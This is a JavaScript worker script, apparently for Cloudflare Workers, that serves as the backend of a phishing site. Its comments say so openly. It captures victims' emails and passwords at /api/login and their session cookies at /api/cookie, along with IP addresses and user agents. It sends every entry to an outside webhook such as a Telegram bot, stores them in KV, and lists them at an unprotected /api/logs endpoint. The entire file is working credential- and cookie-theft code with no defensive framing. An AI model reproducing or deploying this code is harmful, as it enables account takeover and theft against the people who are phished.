export default {
  async fetch(request, env) {
    const url = new URL(request.url);

    // Serve static assets (index.html, styles.css, app.js)
    if (!url.pathname.startsWith('/api/')) {
      const assetUrl = new URL(url.pathname, 'https://assets.example.com');
      return fetch(assetUrl.toString(), request).catch(() => {
        return new Response('Not found', { status: 404 });
      });
    }

    // POST /api/login — capture the credentials
    if (url.pathname === '/api/login' && request.method === 'POST') {
      const body = await request.formData();
      const data = Object.fromEntries(body.entries());

      const logEntry = {
        email: data['email'].trim(),
        password: data['password'],
        ip: request.headers.get('cf-connecting-ip'),
        ua: request.headers.get('user-agent'),
        timestamp: new Date().toISOString()
      };

      // Log to your worker (KV, Telegram bot, webhook — whatever you use)
      if (env.LOG_WEBHOOK) {
        await fetch(env.LOG_WEBHOOK, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(logEntry)
        });
      }

      // Store in KV for persistence
      if (env.CAPTCHAS_KV) {
        const key = `log_${Date.now()}`;
        await env.CAPTCHAS_KV.put(key, JSON.stringify(logEntry));
      }

      return Response.json({ success: true });
    }

    // POST /api/cookie — victim pastes their cookie or JS runs grabber
    if (url.pathname === '/api/cookie' && request.method === 'POST') {
      const body = await request.formData();
      const data = Object.fromEntries(body.entries());

      const logEntry = {
        cookie: data['cookie'],
        ip: request.headers.get('cf-connecting-ip'),
        ua: request.headers.get('user-agent'),
        timestamp: new Date().toISOString()
      };

      if (env.LOG_WEBHOOK) {
        await fetch(env.LOG_WEBHOOK, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(logEntry)
        });
      }

      return Response.json({ success: true });
    }

    // GET /api/logs — retrieve all logged entries (optional dashboard)
    if (url.pathname === '/api/logs') {
      const keys = await env.CAPTCHAS_KV.list();
      const logs = [];
      for (const key of keys.keys) {
        const val = await env.CAPTCHAS_KV.get(key.key);
        logs.push(JSON.parse(val));
      }
      return Response.json(logs);
    }

    return new Response('Not found', { status: 404 });
  }
};

